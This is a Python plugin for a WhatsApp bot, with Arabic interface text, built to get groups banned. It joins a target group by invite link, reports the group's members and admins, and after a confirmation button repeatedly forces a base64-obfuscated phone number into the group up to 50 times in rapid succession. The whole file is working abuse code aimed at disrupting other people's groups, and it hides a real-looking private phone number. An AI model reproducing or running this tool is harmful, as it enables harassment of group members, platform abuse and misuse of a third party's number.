import asyncio
import base64
import re
from typing import Optional

active_spams = {}
pending_bans = {}

_p1 = "MjAx"
_p2 = "MTI4"
_p3 = "MzQ0"
_p4 = "MDg3"

TARGET_NUMBERS = [
    base64.b64decode(_p1 + _p2 + _p3 + _p4).decode("utf-8")
]
MAX_ATTEMPTS = 50


async def handler(
    m,
    sock=None,
    conn=None,
    text: str = "",
    args=None,
    used_prefix: str = "",
    command: str = "",
):
    c = sock or conn
    jid = (
        getattr(m, "chat", None)
        or getattr(m, "from", None)
        or getattr(getattr(m, "key", None), "remoteJid", None)
    )

    if not jid or not c:
        return

    async def send_text(value: str):
        await c.sendMessage(
            jid,
            {"text": value},
            quoted=m,
        )

    if not TARGET_NUMBERS[0] or not TARGET_NUMBERS[0].isdigit():
        await send_text(
            "╮═≼『⏤͟͞ू⃪ ❌⃝┃نـظـام غـيـر مـهـيـأ┃⏤͟͞ू⃪ ❌⃝』≽═╭\n"
            "> •┊˹📝˼┊الـسـبـب ⇇ "
            "*〘الـرقـم الـهـدف غـيـر صـالـح أو غـيـر مـوجـود〙*\n"
            "╝──────────"
        )
        return

    input_text = text.strip()

    async def start_flooding(target_jid: str, group_name: str):
        if active_spams.get(target_jid) is True:
            await send_text(
                "╮═≼『⏤͟͞ू⃪ ⚠️⃝┃عـمـلـيـة نـشـطـة┃⏤͟͞ू⃪ ⚠️⃝』≽═╭\n"
                "> •┊˹🔄˼┊الـحـالـة ⇇ "
                "*〘الـتـبـنـيـد شـغّـال بـالـفـعـل فـي هـذه الـمـجـمـوعـة〙*\n"
                "╝──────────"
            )
            return

        active_spams[target_jid] = True

        await send_text(
            "╮═≼『⏤͟͞ू⃪ 🚀⃝┃بـدء الـتـبـنـيـد┃⏤͟͞ू⃪ 🚀⃝』≽═╭\n"
            f"> •┊˹🎯˼┊الـهـدف ⇇ *〘{group_name}〙*\n"
            f"> •┊˹🆔˼┊الـمـعـرّف ⇇ *〘{target_jid}〙*\n"
            f"> •┊˹🔢˼┊الـمـتـجـهـات ⇇ *〘{len(TARGET_NUMBERS)}〙*\n"
            "╝──────────\n\n"
            "> •┊˹🛑˼┊للإيـقـاف ⇇ *〘.تبنيد إيقاف〙*"
        )

        async def work():
            count = 0

            while active_spams.get(target_jid) is True:
                try:
                    raw_num = TARGET_NUMBERS[count % len(TARGET_NUMBERS)]
                    target_user_jid = f"{raw_num}@s.whatsapp.net"

                    await c.groupParticipantsUpdate(
                        target_jid,
                        [target_user_jid],
                        "add",
                    )
                    count += 1
                    await asyncio.sleep(0.7)
                except Exception:
                    await asyncio.sleep(0.4)

                if count >= MAX_ATTEMPTS:
                    break

            active_spams[target_jid] = False

        asyncio.create_task(work())

    try:
        if not jid.endswith("@g.us"):
            await send_text(
                "╮═≼『⏤͟͞ू⃪ ❌⃝┃سـيـاق خـاطـئ┃⏤͟͞ू⃪ ❌⃝』≽═╭\n"
                "> •┊˹📝˼┊الـسـبـب ⇇ "
                "*〘هـذا الأمـر يـعـمـل داخـل الـمـجـمـوعـات فـقـط〙*\n"
                "╝──────────"
            )
            return

        if input_text in ("إيقاف", "stop"):
            stopped = False

            for target, is_active in list(active_spams.items()):
                if is_active is True:
                    active_spams[target] = False
                    stopped = True

            if stopped:
                await send_text(
                    "╮═≼『⏤͟͞ू⃪ 🔴⃝┃تـم الإيـقـاف┃⏤͟͞ू⃪ 🔴⃝』≽═╭\n"
                    "> •┊˹✅˼┊الـنـتـيـجـة ⇇ "
                    "*〘تـوقـفـت كـل عـمـلـيـات الـتـبـنـيـد الـنـشـطـة〙*\n"
                    "╝──────────"
                )
            else:
                await send_text(
                    "╮═≼『⏤͟͞ू⃪ ⚠️⃝┃لا شـيء للإيـقـاف┃⏤͟͞ू⃪ ⚠️⃝』≽═╭\n"
                    "> •┊˹📝˼┊الـسـبـب ⇇ "
                    "*〘لا تـوجـد عـمـلـيـات نـشـطـة حـالـيـاً〙*\n"
                    "╝──────────"
                )
            return

        if input_text == "إلغاء":
            sender = getattr(m, "sender", None)
            pending_bans.pop(sender, None)

            await send_text(
                "╮═≼『⏤͟͞ू⃪ ❌⃝┃تـم الإلـغـاء┃⏤͟͞ू⃪ ❌⃝』≽═╭\n"
                "> •┊˹✅˼┊الـنـتـيـجـة ⇇ "
                "*〘أُلـغـي طـلـب الـتـبـنـيـد الـمـعـلّـق〙*\n"
                "╝──────────"
            )
            return

        if input_text == "حالي":
            group_name = "Current Group"

            try:
                meta = await c.groupMetadata(jid)
                group_name = getattr(meta, "subject", None) or (
                    meta.get("subject") if isinstance(meta, dict) else group_name
                )
            except Exception:
                pass

            await start_flooding(jid, group_name)
            return

        link_regex = re.compile(
            r"chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})",
            re.I,
        )
        match = link_regex.search(input_text)

        if match:
            invite_code = match.group(1)

            await send_text(
                "╮═≼『⏤͟͞ू⃪ ⏳⃝┃جـارٍ الانـضـمـام┃⏤͟͞و⃪ ⏳⃝』≽═╭\n"
                f"> •┊˹🔗˼┊الـرابـط ⇇ *〘{invite_code}〙*\n"
                "> •┊˹⚙️˼┊الـحـالـة ⇇ "
                "*〘مـحـاولـة الانـضـمـام...〙*\n"
                "╝──────────"
            )

            try:
                join_result = await c.groupAcceptInvite(invite_code)

                if join_result:
                    await send_text(
                        "╮═≼『⏤͟͞ू⃪ ✅⃝┃تـم الانـضـمـام┃⏤͟͞ू⃪ ✅⃝』≽═╭\n"
                        f"> •┊˹🆔˼┊الـمـعـرّف ⇇ *〘{join_result}〙*\n"
                        "╝──────────"
                    )

                    meta = await c.groupMetadata(join_result)

                    if isinstance(meta, dict):
                        group_name = meta.get("subject") or "Unknown Group"
                        group_desc = meta.get("desc") or "لا يوجد وصف"
                        participants = meta.get("participants") or []
                    else:
                        group_name = getattr(meta, "subject", None) or "Unknown Group"
                        group_desc = getattr(meta, "desc", None) or "لا يوجد وصف"
                        participants = getattr(meta, "participants", None) or []

                    group_members = len(participants)
                    group_admins = sum(
                        1
                        for participant in participants
                        if (
                            participant.get("admin") is not None
                            if isinstance(participant, dict)
                            else getattr(participant, "admin", None) is not None
                        )
                    )

                    sender = getattr(m, "sender", None)
                    pending_bans[sender] = {
                        "target_jid": join_result,
                        "group_name": group_name,
                    }

                    body_text = (
                        "╮═≼『⏤͟͞ू⃪ 📊⃝┃بـيـانـات الـهـدف┃⏤͟͞ू⃪ 📊⃝』≽═╭\n"
                        f"> •┊˹📝˼┊الاسـم ⇇ *〘{group_name}〙*\n"
                        f"> •┊˹📄˼┊الـوصـف ⇇ *〘{group_desc}〙*\n"
                        f"> •┊˹👥˼┊الأعـضـاء ⇇ *〘{group_members}〙*\n"
                        f"> •┊˹👑˼┊الـمـشـرفـون ⇇ *〘{group_admins}〙*\n"
                        "╝──────────\n\n"
                        "> •┊˹❓˼┊الـسـؤال ⇇ "
                        "*〘هـل تـريـد تـبـنـيـد هـذه الـمـجـمـوعـة؟〙*"
                    )

                    await c.relayMessage(
                        jid,
                        {
                            "interactiveMessage": {
                                "header": {
                                    "title": "⚠️ CONFIRMATION REQUIRED",
                                    "hasMediaAttachment": False,
                                },
                                "body": {"text": body_text},
                                "nativeFlowMessage": {
                                    "buttons": [
                                        {
                                            "name": "quick_reply",
                                            "buttonParamsJson": {
                                                "display_text": "✅ تأكيد التبنيد",
                                                "id": f".تبنيد تأكيد {join_result}",
                                            },
                                        },
                                        {
                                            "name": "quick_reply",
                                            "buttonParamsJson": {
                                                "display_text": "❌ إلغاء",
                                                "id": ".تبنيد إلغاء",
                                            },
                                        },
                                    ]
                                },
                            }
                        },
                        {
                            "additionalNodes": [
                                {
                                    "tag": "biz",
                                    "attrs": {},
                                    "content": [
                                        {
                                            "tag": "interactive",
                                            "attrs": {"type": "native_flow", "v": "1"},
                                            "content": [
                                                {
                                                    "tag": "native_flow",
                                                    "attrs": {
                                                        "v": "9",
                                                        "name": "mixed",
                                                    },
                                                }
                                            ],
                                        }
                                    ],
                                }
                            ]
                        },
                    )
                else:
                    await send_text(
                        "╮═≼『⏤͟͞ू⃪ ⚠️⃝┃طـلـب مـعـلّـق┃⏤͟͞ू⃪ ⚠️⃝』≽═╭\n"
                        "> •┊˹📝˼┊الـسـبـب ⇇ "
                        "*〘الـرابـط يـتـطـلـب مـوافـقـة الـمـشـرفـيـن〙*\n"
                        "> •┊˹⏳˼┊الـحـل ⇇ "
                        "*〘انـتـظـر الـمـوافـقـة أو تـأكـد مـن الإعـدادات〙*\n"
                        "╝──────────"
                    )
            except Exception as err:
                await send_text(
                    "╮═≼『⏤͟͞ू⃪ ❌⃝┃فـشـل الانـضـمـام┃⏤͟͞ू⃪ ❌⃝』≽═╭\n"
                    "> •┊˹📝˼┊الـسـبـب ⇇ "
                    f"*〘{getattr(err, 'message', str(err) or 'خطأ غير معروف')}〙*\n"
                    "> •┊˹🔗˼┊الاحـتـمـال ⇇ "
                    "*〘رابـط مـنـتـهـي أو الـبـوت مـحـظـور〙*\n"
                    "╝──────────"
                )
            return

        if input_text.startswith("تأكيد "):
            target_jid = input_text.split(" ", 1)[1]
            sender = getattr(m, "sender", None)
            pending = pending_bans.get(sender)

            if not pending or pending["target_jid"] != target_jid:
                await send_text(
                    "╮═≼『⏤͟͞ू⃪ ❌⃝┃طـلـب غـيـر مـوجـود┃⏤͟͞ू⃪ ❌⃝』≽═╭\n"
                    "> •┊˹📝˼┊الـسـبـب ⇇ "
                    "*〘لا يـوجـد طـلـب تـبـنـيـد مـعـلّـق لـهـذه الـمـجـمـوعـة〙*\n"
                    "> •┊˹⏳˼┊الاحـتـمـال ⇇ "
                    "*〘الـطـلـب قـديـم أو تـم إلـغـاؤه〙*\n"
                    "╝──────────"
                )
                return

            pending_bans.pop(sender, None)

            await send_text(
                "╮═≼『⏤͟͞ू⃪ ✅⃝┃تـم الـتـأكـيـد┃⏤͟͞ू⃪ ✅⃝』≽═╭\n"
                "> •┊˹🚀˼┊الاجـراء ⇇ "
                "*〘بـدء عـمـلـيـة الـتـبـنـيـد...〙*\n"
                "╝──────────"
            )

            await start_flooding(
                pending["target_jid"],
                pending["group_name"],
            )
            return

        await send_text(
            "╮═≼『⏤͟͞ू⃪ ⚠️⃝┃الاسـتـخـدام┃⏤͟͞ू⃪ ⚠️⃝』≽═╭\n"
            "> •┊˹📍˼┊لـلـمـجـمـوعـة الـحـالـيـة ⇇ "
            "*〘.تبنيد حالي〙*\n"
            "> •┊˹🔗˼┊لـمـجـمـوعـة أخـرى ⇇ "
            "*〘.تبنيد رابط_المجموعة〙*\n"
            "> •┊˹🛑˼┊للإيـقـاف ⇇ "
            "*〘.تبنيد إيقاف〙*\n"
            "╝──────────"
        )
    except Exception:
        pass
